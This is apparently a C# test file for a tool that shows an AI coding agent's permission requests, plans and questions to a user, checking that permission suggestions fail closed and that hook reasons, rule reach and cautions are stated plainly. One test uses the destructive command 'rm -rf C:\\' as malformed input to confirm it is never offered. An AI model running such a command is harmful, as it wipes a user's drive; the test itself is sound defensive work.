    private const string LocalRule = """[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git init:*"}],"behavior":"allow","destination":"localSettings"}]""";

    /// <summary>What it suggested for an Edit or a Write in the folder (control-ask, control-edit): the mode accept edits, for the session.</summary>
    private const string EditsMode = """[{"type":"setMode","mode":"acceptEdits","destination":"session"}]""";

    /// <summary>What it suggested for a Write to a folder beside the working one (control-outside): the mode, and the folder, both for the session.</summary>
    private const string OtherFolder = """[{"type":"setMode","mode":"acceptEdits","destination":"session"},{"type":"addDirectories","directories":["C:\\other"],"destination":"session"}]""";

    /// <summary>What a hook's question brought (hook-ask-control): the hook's reason and its kind, its event and source, and no suggestion.</summary>
    private const string HookMembers = ",\"decision_reason\":\"The guard asks before its own files change.\",\"decision_reason_type\":\"hook\",\"decision_reason_hook_event\":\"PreToolUse\",\"decision_reason_hook_source\":\"settings\"";

    [Fact]
    public void Claude_Codes_suggestion_is_the_fourth_answer_said_with_its_true_reach()
    {
        var shell = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Bash", "{\"command\":\"git init\"}", suggestions: LocalRule))!);
        Assert.Equal(
            ["1. No", "2. No, and tell Claude why", "3. Yes, once", @"4. Yes, and from now on in this folder, written by Claude Code into .claude\settings.local.json, allow: Bash(git init:*)", "5. Explain what Claude asks to do"],
            shell.Current.Options.Select(option => $"{option.Key}. {option.Text}"));
        // No is still where the list starts, and the caution is still the question's text (rule 11).
        Assert.Equal(StreamAsking.RefuseKey, shell.Current.Options[0].Key);
        Assert.Equal([AiCaution.Asked("Claude")], shell.Current.Text);

        var edit = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{\"file_path\":\"a.txt\",\"content\":\"x\"}", suggestions: EditsMode))!);
        Assert.Equal("Yes, and for this session, turn accept edits on", edit.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text);

        var outside = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{\"file_path\":\"C:\\\\other\\\\a.txt\",\"content\":\"x\"}", suggestions: OtherFolder))!);
        Assert.Equal(
            @"Yes, and for this session, turn accept edits on, and for this session, let Claude work in: C:\other",
            outside.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text);
    }

    [Fact]
    public void The_fourth_answer_gives_back_what_Claude_Code_suggested_unchanged()
    {
        var ask = ClaudeCodeStream.ReadAsk(Question("Write", "{\"file_path\":\"C:\\\\other\\\\a.txt\",\"content\":\"x\"}", suggestions: OtherFolder))!;
        var yes = Json(new StreamAsking(ask).Answer(StreamAsking.LastingKey)!);
        Assert.Equal("allow", yes.GetProperty("behavior").GetString());
        Assert.Equal("x", yes.GetProperty("updatedInput").GetProperty("content").GetString());
        Assert.Equal(Json(OtherFolder).GetRawText(), yes.GetProperty("updatedPermissions").GetRawText());
    }

    [Fact]
    public void The_explanation_shows_the_exact_rule_and_where_Claude_Code_keeps_it()
    {
        var text = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Bash", "{\"command\":\"git init\"}", suggestions: LocalRule))!).ExplainText;
        Assert.StartsWith(AiCaution.ToolCall("Claude"), text, StringComparison.Ordinal);
        Assert.Contains("Answer 4 gives Claude Code back what Claude Code itself suggested, unchanged, and axKit keeps none of it. Claude Code will then:", text, StringComparison.Ordinal);
        Assert.Contains(@"- from now on in this folder, written by Claude Code into .claude\settings.local.json, allow: Bash(git init:*)", text, StringComparison.Ordinal);
    }

    /// <summary>
    /// The lasting yes says its reach first (the second reader, 2026-12-16): a rule without content is every use of its
    /// tool; a long rule or one of several lines is cut in the answer's label, with the mark that more follows, and the
    /// explanation shows it whole.
    /// </summary>
    [Fact]
    public void The_lasting_yes_says_its_reach_first_and_cuts_a_long_rule_in_the_label_alone()
    {
        string Label(StreamAsking asking) => asking.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text;
        string Suggesting(string rule) => "[{\"type\":\"addRules\",\"rules\":[" + rule + "],\"behavior\":\"allow\",\"destination\":\"session\"}]";

        var every = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Bash", "{\"command\":\"x\"}", suggestions: Suggesting("{\"toolName\":\"Bash\"}")))!);
        Assert.Equal(StreamAsking.LastingStart + "for this session, allow: every use of Bash", Label(every));

        var content = "echo " + new string('a', 2 * StreamAsking.LabelPartLimit) + ":*";
        var rule = "Bash(" + content + ")";
        var longRule = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Bash", "{\"command\":\"x\"}", suggestions: Suggesting("{\"toolName\":\"Bash\",\"ruleContent\":" + JsonSerializer.Serialize(content) + "}")))!);
        Assert.Equal(StreamAsking.LastingStart + "for this session, allow: " + rule[..StreamAsking.LabelPartLimit] + StreamAsking.MoreWords, Label(longRule));
        Assert.Contains("- for this session, allow: " + rule + "\n", longRule.ExplainText, StringComparison.Ordinal);

        var lines = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Bash", "{\"command\":\"x\"}", suggestions: Suggesting("{\"toolName\":\"Bash\",\"ruleContent\":\"echo one\\necho two\"}")))!);
        Assert.Equal(StreamAsking.LastingStart + "for this session, allow: Bash(echo one" + StreamAsking.MoreWords, Label(lines));
        Assert.DoesNotContain("echo two", Label(lines), StringComparison.Ordinal);
        Assert.Contains("echo two)", lines.ExplainText, StringComparison.Ordinal);
    }

    /// <summary>
    /// A rule whose reach is wider than its tool's name never says less than Claude Code allows (the phase's reading of
    /// 2026-12-22): the label ends with the mark that more follows, once, and the explanation's line and the
    /// conversation's line after the answer name the family.
    /// </summary>
    [Theory]
    [InlineData("Edit", "", "every use of Edit")]
    [InlineData("Edit", "src/**", "Edit(src/**)")]
    [InlineData("Read", "./docs/**", "Read(./docs/**)")]
    [InlineData("mcp__github", "", "every use of mcp__github")]
    public void A_rule_of_a_family_says_more_follows_in_the_label_and_names_the_family_whole(string tool, string content, string said)
    {
        var rule = "{\"toolName\":" + JsonSerializer.Serialize(tool) + (content.Length == 0 ? string.Empty : ",\"ruleContent\":" + JsonSerializer.Serialize(content)) + "}";
        var asking = new StreamAsking(ClaudeCodeStream.ReadAsk(Question(tool, "{\"file_path\":\"a.txt\"}", suggestions: "[{\"type\":\"addRules\",\"rules\":[" + rule + "],\"behavior\":\"allow\",\"destination\":\"session\"}]"))!);
        var family = tool.StartsWith("mcp__", StringComparison.Ordinal) ? LastingReach.ServerTools + "github" : LastingReachTests.FamilyWords(tool);
        Assert.Equal(family, LastingReach.Family(tool));

        var label = asking.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text;
        Assert.Equal(StreamAsking.LastingStart + "for this session, allow: " + said + StreamAsking.MoreWords, label);

        var whole = "for this session, allow: " + said + LastingReach.FamilyStart + family;
        Assert.Contains("\n- " + whole + "\n", asking.ExplainText, StringComparison.Ordinal);
        Assert.Equal($"You allowed Claude's use of {tool}, and gave Claude Code back its suggestion: {whole}.", asking.StandingWords(StreamAsking.LastingKey));
    }

    [Fact]
    public void A_long_rule_of_a_family_says_more_follows_once()
    {
        var content = "src/" + new string('a', 2 * StreamAsking.LabelPartLimit);
        var asking = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Edit", "{\"file_path\":\"a.txt\"}", suggestions: "[{\"type\":\"addRules\",\"rules\":[{\"toolName\":\"Edit\",\"ruleContent\":" + JsonSerializer.Serialize(content) + "}],\"behavior\":\"allow\",\"destination\":\"session\"}]"))!);
        var label = asking.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text;
        Assert.Equal(StreamAsking.LastingStart + "for this session, allow: " + ("Edit(" + content + ")")[..StreamAsking.LabelPartLimit] + StreamAsking.MoreWords, label);
    }

    [Fact]
    public void A_reason_of_several_lines_is_one_line()
    {
        var hook = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{}", more: ",\"decision_reason_type\":\"hook\",\"decision_reason\":\"first\\r\\n\\n  second\\nthird \""))!);
        Assert.Equal(StreamAsking.HookReasonStart + "first second third", hook.Current.Text[^1]);
        Assert.Contains(StreamAsking.HookReasonStart + "first second third\n", hook.ExplainText, StringComparison.Ordinal);

        var own = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{}", more: ",\"decision_reason\":\"one\\ntwo\""))!);
        Assert.Contains("Claude Code's reason for asking: one two\n", own.ExplainText, StringComparison.Ordinal);
    }

    /// <summary>Who asks, why, and what answer 4 does stand before the call's input in the explanation, so that nothing of the input can stand in front of them.</summary>
    [Fact]
    public void Who_asks_and_what_answer_4_does_come_before_what_the_call_holds()
    {
        var text = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Bash", "{\"command\":\"git init\"}", suggestions: LocalRule, more: ",\"decision_reason\":\"why\""))!).ExplainText;
        var holds = text.IndexOf("\nWhat the call holds:\n", StringComparison.Ordinal);
        Assert.True(holds > 0);
        Assert.True(text.IndexOf("Claude Code's reason for asking: why", StringComparison.Ordinal) is var reason && reason > 0 && reason < holds);
        Assert.True(text.IndexOf("Answer 4 gives", StringComparison.Ordinal) is var lasting && lasting > 0 && lasting < holds);
        Assert.True(text.IndexOf("command: git init", StringComparison.Ordinal) > holds);

        var hook = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{\"content\":\"x\"}", more: HookMembers))!).ExplainText;
        Assert.True(hook.IndexOf(StreamAsking.HookReasonStart, StringComparison.Ordinal) < hook.IndexOf("What the call holds:", StringComparison.Ordinal));
    }

    [Fact]
    public void A_suggestion_not_known_is_never_offered_and_the_fourth_answer_is_the_windows_yes_for_the_session()
    {
        // Each of these alone, and beside a suggestion that is known: fail closed, never a part of what was suggested.
        string[] unknown =
        [
            """{"type":"removeRules","rules":[{"toolName":"Bash"}],"behavior":"allow","destination":"session"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash"}],"behavior":"deny","destination":"session"}""",
            """{"type":"addRules","rules":[{"ruleContent":"x"}],"behavior":"allow","destination":"session"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash"}],"behavior":"allow","destination":"cliArg"}""",
            """{"type":"setMode","mode":"bypassPermissions","destination":"session"}""",
            """{"type":"setMode","mode":"acceptEdits","destination":"userSettings"}""",
            """{"type":"addDirectories","directories":["C:\\a",7],"destination":"session"}""",
            """{"type":"addDirectories","directories":[],"destination":"session"}""",
            "\"text\"",
            // A closed set of members for each kind and for a rule (the second reader, 2026-12-16).
            """{"type":"addRules","rules":[{"toolName":"Bash"}],"behavior":"ask","destination":"session"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash"}],"destination":"session"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":7}],"behavior":"allow","destination":"session"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":null}],"behavior":"allow","destination":"session"}""",
            """{"type":"addRules","rules":{"toolName":"Bash"},"behavior":"allow","destination":"session"}""",
            """{"type":"setMode","mode":"acceptEdits","destination":"session","also":"more"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash"}],"behavior":"allow","destination":"session","also":"more"}""",
            """{"type":"addDirectories","directories":["C:\\a"],"destination":"session","also":"more"}""",
            """{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"x","also":"more"}],"behavior":"allow","destination":"session"}""",
        ];
        foreach (var entry in unknown)
        {
            foreach (var suggestions in new[] { "[" + entry + "]", "[" + EditsMode[1..^1] + "," + entry + "]" })
            {
                var asking = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{\"file_path\":\"a.txt\",\"content\":\"x\"}", suggestions: suggestions))!);
                Assert.False(asking.OffersLasting, suggestions);
                Assert.True(asking.OffersSessionYes, suggestions);
                Assert.Equal(StreamAsking.LastingStart + StreamAsking.SessionAnyUse + "Write", asking.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text);
                Assert.False(Json(asking.Answer(StreamAsking.LastingKey)!).TryGetProperty("updatedPermissions", out _), suggestions);
                Assert.NotNull(asking.LastingWithheld);
                Assert.Contains(StreamAsking.NotDescribed, asking.ExplainText, StringComparison.Ordinal);
            }
        }

        // The log hears of it by a plain word alone.
        var odd = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{}", suggestions: """[{"type":"rm -rf C:\\","destination":"session"}]"""))!);
        Assert.Equal("a suggestion not offered, of the kind (another word)", odd.LastingWithheld);
        Assert.Null(Asking("tool").LastingWithheld);
    }

    [Fact]
    public void A_hooks_question_says_a_hook_asks_shows_its_reason_as_the_hooks_and_offers_the_windows_yes_for_the_session()
    {
        // Even beside a suggestion, which no hook's question was measured to bring: Claude Code's own lasting yes is not
        // offered, since the hook asks again at every call; the fourth answer is the window's yes for the session, for
        // this hook asking this about this tool (the maintainer, 2026-12-18), and the question is extra sensitive.
        var asking = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{\"file_path\":\"C:\\\\work\\\\SPEC.md\",\"content\":\"x\"}", suggestions: EditsMode, more: HookMembers))!, @"C:\work");
        var question = asking.Current;
        Assert.Equal(AiCaution.ExtraSensitive + "A hook asks before Claude uses Write: SPEC.md", question.Title);
        Assert.Equal([AiCaution.Asked("Claude"), AiCaution.ExtraCare, StreamAsking.HookReasonStart + "The guard asks before its own files change."], question.Text);
        Assert.Equal(
            ["1. No", "2. No, and tell Claude why", "3. Yes, once", "4. " + StreamAsking.LastingStart + StreamAsking.SessionHookAsks + "Write", "5. Explain what Claude asks to do"],
            question.Options.Select(option => $"{option.Key}. {option.Text}"));
        Assert.Equal(AskType.Permission, question.Kind);
        Assert.False(asking.OffersLasting);
        Assert.True(asking.OffersSessionYes);
        Assert.Equal("a hook asks", asking.LastingWithheld);
        Assert.Contains(StreamAsking.HookReasonStart + "The guard asks before its own files change.", asking.ExplainText, StringComparison.Ordinal);
        Assert.Contains(StreamAsking.HookNoLasting, asking.ExplainText, StringComparison.Ordinal);
        // The answer gives back nothing of the suggestion: Yes, once's answer, and the window remembers.
        var yes = Json(asking.Answer(StreamAsking.LastingKey)!);
        Assert.Equal("allow", yes.GetProperty("behavior").GetString());
        Assert.False(yes.TryGetProperty("updatedPermissions", out _));

        // A hook that gave no reason says so; its hidden characters are written out.
        var bare = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{}", more: ",\"decision_reason_hook_event\":\"PreToolUse\""))!);
        Assert.Equal(AiCaution.ExtraSensitive + "A hook asks before Claude uses Write", bare.Current.Title);
        Assert.Equal(StreamAsking.HookNoReason, bare.Current.Text[^1]);
        Assert.Equal(StreamAsking.LastingStart + StreamAsking.SessionHookNoReason + "Write", bare.Current.Options.Single(option => option.Key == StreamAsking.LastingKey).Text);
        var hidden = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{}", more: ",\"decision_reason_type\":\"hook\",\"decision_reason\":\"a\\u0000b\""))!);
        Assert.Equal(StreamAsking.HookReasonStart + "a‹U+0000›b", hidden.Current.Text[^1]);
    }

    [Fact]
    public void Claude_Codes_own_reason_is_in_the_explanation_as_Claude_Codes()
    {
        var asking = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", "{}", more: ",\"decision_reason\":\"Path is outside allowed working directories\",\"decision_reason_type\":\"workingDir\""))!);
        Assert.Equal(AiCaution.ExtraSensitive + "Claude asks to use Write", asking.Current.Title);
        Assert.Equal([AiCaution.Asked("Claude"), AiCaution.ExtraCare], asking.Current.Text);
        Assert.Contains("Claude Code's reason for asking: Path is outside allowed working directories", asking.ExplainText, StringComparison.Ordinal);
    }

    [Fact]
    public void The_explaining_answer_answers_nothing_and_its_text_begins_with_the_caution()
    {
        var asking = Asking("tool");
        Assert.True(asking.Explains(StreamAsking.ExplainKey));
        Assert.True(asking.Explains(" 5 "));
        Assert.False(asking.Explains(StreamAsking.OnceKey));
        Assert.Null(asking.Answer(StreamAsking.ExplainKey));
        Assert.Null(asking.Answer("9"));
        Assert.Null(asking.Answer(string.Empty));

        Assert.Equal("What Claude asks to do", asking.ExplainTitle);
        var lines = asking.ExplainText.Split('\n');
        Assert.Equal(AiCaution.ToolCall("Claude"), lines[0]);
        Assert.Equal(string.Empty, lines[1]);
        // The tool, then what the fourth answer does (the window's yes for the session here), then the call.
        Assert.Equal(["Tool: Bash", string.Empty, StreamAsking.NoLasting], lines[2..5]);
        Assert.Equal(StreamAsking.SessionKept, lines[6]);
        Assert.Equal([string.Empty, "What the call holds:", "command: ping -n 2 127.0.0.1", "description: Ping localhost twice"], lines[7..]);
    }

    [Fact]
    public void The_caution_of_a_tool_call_says_who_asks_that_it_can_be_wrong_that_nothing_is_checked_and_whose_act_it_is()
    {
        // Bundle rule 11 (docs/axKit/SPEC.md AX-11.12): the four things every such place says, in the one place of the words.
        var caution = AiCaution.ToolCall("Claude");
        Assert.StartsWith("Claude, an AI model, asks to do this", caution);
        Assert.Contains("It can be wrong", caution);
        Assert.Contains("axKit has checked none of it", caution);
        Assert.Contains("Allowing it is your own act", caution);
        Assert.Contains("If you do not understand what it does, do not allow it.", caution);
    }

    [Fact]
    public void A_text_of_several_lines_stands_on_lines_of_its_own_in_the_explanation()
    {
        var ask = ClaudeCodeStream.ReadAsk(Question("Write", "{\"file_path\":\"C:\\\\work\\\\a.txt\",\"content\":\"first\\r\\nsecond\\nthird\",\"count\":3}"))!;
        var lines = new StreamAsking(ask).ExplainText.Split('\n');
        Assert.Equal("Tool: Write", lines[2]);
        Assert.Equal(["What the call holds:", @"file_path: C:\work\a.txt", "content:", "first", "second", "third", "count: 3"], lines[Array.IndexOf(lines, "What the call holds:")..]);
    }

    /// <summary>
    /// The explanation is a notice's text, read by heading (the bundle's heading letters over <c>MarkdownOutline</c>):
    /// a line of the call's input that would start a heading, a heading's underline, a code block or a comment has its
    /// first character written as its code, as <c>McpRun.OnItsOwnLine</c> writes it for axKit Tools' explanation,
    /// so that no heading in it is one the input made; every other line is as it came.
    /// </summary>
    [Fact]
    public void The_lines_of_a_calls_input_start_no_heading_in_the_explanation()
    {
        var json = """{"### deep":"x","content":"# Read this first\n```\n<!-- x\nTitle\n===\n\n---\n- item"}""";
        var text = new StreamAsking(ClaudeCodeStream.ReadAsk(Question("Write", json))!).ExplainText;
        var lines = text.Split('\n');
        Assert.Equal(
            ["What the call holds:", "‹U+0023›## deep: x", "content:", "‹U+0023› Read this first", "‹U+0060›``", "‹U+003C›!-- x", "Title", "‹U+003D›==", string.Empty, "---", "- item"],
            lines[Array.IndexOf(lines, "What the call holds:")..]);
        Assert.Empty(AxKit.Core.MarkdownOutline.Headings(text));
    }

    [Fact]
    public void Escape_refuses_a_tool_call()
    {
        var no = Json(Asking("tool").Escape()!);
        Assert.Equal("deny", no.GetProperty("behavior").GetString());
        Assert.Equal(Json(StreamAsking.Refusal()).GetProperty("message").GetString(), no.GetProperty("message").GetString());
    }

    [Fact]
    public void Claudes_own_questions_are_asked_one_after_another_and_answered_as_a_whole()
    {
        var asking = Asking("two-questions");

        var first = asking.Current;
        Assert.Equal("What is your favourite colour?", first.Title);
        Assert.Empty(first.Text);
        Assert.Equal((1, 2), first.Step);
        Assert.False(first.AllowsSeveral);
        // A choice whose description only repeats its name is shown by its name; Other is last.
        Assert.Equal(["1. Red", "2. Green", "3. Blue", "4. Other"], first.Options.Select(option => $"{option.Key}. {option.Text}"));

        Assert.Null(asking.Answer("2"));
        var second = asking.Current;
        Assert.Equal("Which fruits do you like?", second.Title);
        Assert.Equal((2, 2), second.Step);
        Assert.True(second.AllowsSeveral);
        Assert.Null(asking.WordsPrompt);

        var answer = Json(asking.Answer("1,3")!);
        Assert.Equal("allow", answer.GetProperty("behavior").GetString());
        var answers = answer.GetProperty("updatedInput").GetProperty("answers");
        Assert.Equal("Green", answers.GetProperty("What is your favourite colour?").GetString());
        Assert.Equal("Apple, Cherry", answers.GetProperty("Which fruits do you like?").GetString());
        // The questions go back as they were asked.
        Assert.Equal(2, answer.GetProperty("updatedInput").GetProperty("questions").GetArrayLength());
    }

    [Fact]
    public void Claudes_own_questions_answered_as_a_whole_leave_the_record_the_screen_prints()
    {
        // stream-mode.md SM-7.5: the record Claude Code's screen prints in the answered question's place, its label and
        // a row for each question, so that the conversation keeps the answer as with the screen.
        var asking = Asking("two-questions");
        Assert.Empty(asking.AnswerRecord);
        Assert.Null(asking.Answer("2"));
        Assert.Empty(asking.AnswerRecord);
        Assert.NotNull(asking.Answer("1,3"));

        Assert.Equal(
            [ClaudeCodeTexts.AnsweredLabelText, "· What is your favourite colour? → Green", "· Which fruits do you like? → Apple, Cherry"],
            asking.AnswerRecord);
        // The label as Claude Code's screen printed it: the bullet, a no-break space (U+00A0), then a plain space. A
        // rewrite of the table could make it a plain space unseen.
        Assert.Equal(new string([(char)0x25CF, (char)0xA0, ' ']), ClaudeCodeTexts.AnsweredLabelText[..3]);

        // The rows start with the table's words.
        Assert.All(asking.AnswerRecord.Skip(1), row => Assert.StartsWith(ClaudeCodeTexts.AnsweredRowStart, row));

        // The user's own words are the answer's.
        var own = Asking("question");
        Assert.Null(own.Answer("3"));
        Assert.NotNull(own.Answer("tulip"));
        Assert.Equal("· Which colour do you prefer? → tulip", own.AnswerRecord[^1]);

        // A refusal answers nothing, and a tool call leaves no such record.
        var refused = Asking("question");
        Assert.NotNull(refused.Escape());
        Assert.Empty(refused.AnswerRecord);
        var tool = Asking("tool");
        Assert.NotNull(tool.Answer(StreamAsking.OnceKey));
        Assert.Empty(tool.AnswerRecord);
    }

    /// <summary>
    /// Two questions of one call with the same text (SPEC.md D33, Answers): Claude Code's answer keys the answers by the
    /// question's text, so it carries the later one alone; the conversation's record keeps each under its own question.
    /// </summary>
    [Fact]
    public void Two_questions_with_the_same_text_are_each_on_record_and_Claude_Code_gets_the_later_answer()
    {
        const string Asked = """{"question":"Which colour?","header":"Colour","multiSelect":false,"options":[{"label":"Red","description":"Red"},{"label":"Blue","description":"Blue"}]}""";
        var ask = ClaudeCodeStream.ReadAsk(System.Text.Encoding.UTF8.GetBytes("""{"tool_name":"AskUserQuestion","input":{"questions":[""" + Asked + "," + Asked + """]},"tool_use_id":"t"}"""))!;
        var asking = new StreamAsking(ask);
        Assert.Null(asking.Answer("1"));
        Assert.Equal((2, 2), asking.Current.Step);
        var answer = Json(asking.Answer("2")!);

        var answers = answer.GetProperty("updatedInput").GetProperty("answers");
        Assert.Equal("Blue", answers.GetProperty("Which colour?").GetString());
        Assert.Single(answers.EnumerateObject());
        Assert.Equal([ClaudeCodeTexts.AnsweredLabelText, "· Which colour? → Red", "· Which colour? → Blue"], asking.AnswerRecord);
    }

    [Fact]
    public void A_choice_that_says_more_than_its_name_shows_Claudes_word_after_the_dash()
    {
        var question = Asking("question").Current;
        Assert.Equal("Which colour do you prefer?", question.Title);
        Assert.Null(question.Step);
        Assert.Equal(["1. Red — Choose red", "2. Blue — Choose blue", "3. Other"], question.Options.Select(option => $"{option.Key}. {option.Text}"));
    }

    [Fact]
    public void An_answer_chosen_in_the_list_is_named_by_its_key_and_its_name()
    {
        // SPEC.md 6.4: an answer chosen in the list is said "Sent: 1, Red", each answer by its key and its name without
        // Claude's word after the dash.
        var question = Asking("question").Current;
        Assert.Equal("1, Red", QuestionOf.Named([question.Options[0]]));

        var several = Asking("two-questions");
        Assert.Null(several.Answer("2"));
        var fruits = several.Current;
        Assert.Equal("1, Apple, 3, Cherry", QuestionOf.Named([fruits.Options[0], fruits.Options[2]]));

        // A permission question's answer, as the list says it: "Sent: 3, Yes, once".
        var tool = Asking("tool").Current;
        Assert.Equal($"{StreamAsking.OnceKey}, Yes, once", QuestionOf.Named([tool.Options.Single(option => option.Key == StreamAsking.OnceKey)]));
    }

    [Fact]
    public void Other_asks_for_the_users_own_words_and_Escape_goes_back_to_the_list()
    {
        var asking = Asking("two-questions");

        Assert.Null(asking.Answer("4"));
        // The row Claude Code's screen shows for it, so that the window names the answer as it does with the screen.
        Assert.Equal("Enter text for option 4 (Other), or Escape for the list:", asking.WordsPrompt);
        Assert.Equal("Other", ClaudeCodeTexts.TextPromptAnswer(asking.WordsPrompt!));
        // Any answer's name is read off the row, and a row that names none gives none.
        Assert.Equal("No, keep planning", ClaudeCodeTexts.TextPromptAnswer(ClaudeCodeTexts.TextPromptFor(3, "No, keep planning")));
        Assert.Null(ClaudeCodeTexts.TextPromptAnswer("Enter text for the name:"));
        Assert.Equal("What is your favourite colour?", asking.Current.Title);

        // No words are no answer; Escape goes back to the same question's list and refuses nothing.
        Assert.Null(asking.Answer("   "));
        Assert.NotNull(asking.WordsPrompt);
        Assert.Null(asking.Escape());
        Assert.Null(asking.WordsPrompt);
        Assert.Equal("What is your favourite colour?", asking.Current.Title);

        Assert.Null(asking.Answer("4"));
        Assert.Null(asking.Answer("  teal  "));
        Assert.Null(asking.WordsPrompt);
        Assert.Equal("Which fruits do you like?", asking.Current.Title);

        // Several answers with Other among them: the names chosen, then the words.
        Assert.Null(asking.Answer("2, 4"));
        Assert.Equal("Enter text for option 4 (Other), or Escape for the list:", asking.WordsPrompt);
        var answers = Json(asking.Answer("figs")!).GetProperty("updatedInput").GetProperty("answers");
        Assert.Equal("teal", answers.GetProperty("What is your favourite colour?").GetString());
        Assert.Equal("Banana, figs", answers.GetProperty("Which fruits do you like?").GetString());
    }

    [Theory]
    [InlineData("")]
    [InlineData("0")]
    [InlineData("5")]
    [InlineData("x")]
    [InlineData("1,2")]
    public void What_is_no_answer_to_a_question_changes_nothing(string keys)
    {
        // The first question takes one answer of four.
        var asking = Asking("two-questions");
        Assert.Null(asking.Answer(keys));
        Assert.Null(asking.WordsPrompt);
        Assert.Equal("What is your favourite colour?", asking.Current.Title);
        Assert.False(asking.Explains("4"));
    }

    [Fact]
    public void Escape_on_a_question_of_Claudes_refuses_the_whole()
    {
        var asking = Asking("two-questions");
        Assert.Null(asking.Answer("1"));
        var no = Json(asking.Escape()!);
        Assert.Equal("deny", no.GetProperty("behavior").GetString());
    }

    /// <summary>
    /// Claude's plan for approval (SM-7.7; the fixture plan, Claude Code 2.1.332): the plan is the question's text, after
    /// the caution, which is heard with it every time (rule 11); the screen's three answers with the no that keeps
    /// planning where the list starts, then the yes that asks before each edit, then auto mode; and one that only opens
    /// the whole plan. No core: the title names no target.
    /// </summary>
    [Fact]
    public void A_plan_is_asked_with_its_text_the_caution_first_and_keep_planning_where_the_list_starts()
    {
        var asking = Asking("plan");
        var question = asking.Current;

        Assert.True(asking.IsPlan);
        Assert.Equal("Claude has a plan and asks to carry it out", question.Title);
        Assert.Equal(AiCaution.PlanAsked("Claude"), question.Text[0]);
        Assert.Equal("Plan: create plan-probe.txt", question.Text[1]);
        Assert.Contains("1. Create plan-probe.txt in the current folder with the content hi (using the Write tool).", question.Text);
        Assert.DoesNotContain(question.Text, line => line.Trim().Length == 0 || line.StartsWith('#'));
        Assert.Equal(["1", "2", "3", "4"], question.Options.Select(option => option.Key));
        Assert.Equal([StreamAsking.KeepPlanningLabel, StreamAsking.PlanManualLabel, StreamAsking.PlanAutoLabel, "Read the whole plan"], question.Options.Select(option => option.Text));
        Assert.StartsWith("No", question.Options[0].Text);
        Assert.Null(question.Core);
    }

    /// <summary>A yes to a plan lets the call run and sets the mode the work goes on in, in the answer (measured: Claude Code's next status names it); the plan then stays in the conversation under the answer.</summary>
    [Theory]
    [InlineData(StreamAsking.PlanManualKey, "default", "You approved Claude's plan, and approve each edit yourself:")]
    [InlineData(StreamAsking.PlanAutoKey, "auto", "You approved Claude's plan, with auto mode:")]
    public void A_yes_to_a_plan_sends_its_mode_and_leaves_the_plan_on_record(string key, string mode, string record)
    {
        var asking = Asking("plan");
        Assert.Empty(asking.AnswerRecord);
        var yes = Json(asking.Answer(key)!);

        Assert.Equal("allow", yes.GetProperty("behavior").GetString());
        Assert.Contains("plan-probe.txt", yes.GetProperty("updatedInput").GetProperty("plan").GetString());
        var update = Assert.Single(yes.GetProperty("updatedPermissions").EnumerateArray());
        Assert.Equal("setMode", update.GetProperty("type").GetString());
        Assert.Equal(mode, update.GetProperty("mode").GetString());
        Assert.Equal("session", update.GetProperty("destination").GetString());
        Assert.Equal(record, asking.AnswerRecord[0]);
        Assert.Contains("Plan: create plan-probe.txt", asking.AnswerRecord);
        Assert.Null(asking.ToldWhyLine);
        // The key of a yes is no lasting yes for a tool.
        Assert.Null(asking.StandingWords(key));
    }

    /// <summary>The no that keeps planning asks for the user's words first, as the screen's does, and sends the plan back with them; Escape from the words goes back to the list.</summary>
    [Fact]
    public void Keep_planning_asks_for_words_then_sends_the_plan_back_with_them()
    {
        var asking = Asking("plan");
        Assert.Equal([StreamAsking.KeepPlanningKey], asking.Current.Options.Where(option => option.AsksForWords).Select(option => option.Key));
        Assert.Null(asking.Answer(StreamAsking.KeepPlanningKey));
        Assert.Equal(ClaudeCodeTexts.TextPromptFor(1, StreamAsking.KeepPlanningLabel), asking.WordsPrompt);

        Assert.Null(asking.Escape());
        Assert.Null(asking.WordsPrompt);
        Assert.Null(asking.Answer(StreamAsking.KeepPlanningKey));
        Assert.Null(asking.Answer("   "));
        var no = Json(asking.Answer("Name it plan-kept.txt")!);

        Assert.Equal("deny", no.GetProperty("behavior").GetString());
        Assert.Equal(ClaudeCodeStream.KeepPlanning("Name it plan-kept.txt"), no.GetProperty("message").GetString());
        Assert.Equal("You sent Claude's plan back to keep planning and told Claude: Name it plan-kept.txt", asking.ToldWhyLine);
        Assert.Empty(asking.AnswerRecord);
        // What Claude is told comes back as the call's result: words for Claude alone, never shown again.
        var result = ClaudeCodeStream.Read("{\"type\":\"user\",\"message\":{\"content\":[{\"type\":\"tool_result\",\"tool_use_id\":\"c\",\"is_error\":true,\"content\":" + JsonSerializer.Serialize(ClaudeCodeStream.KeepPlanning("Name it plan-kept.txt")) + "}]}}");
        Assert.Equal(string.Empty, result.Parts[0].Text);
        Assert.Equal(string.Empty, result.Parts[0].Output);
    }

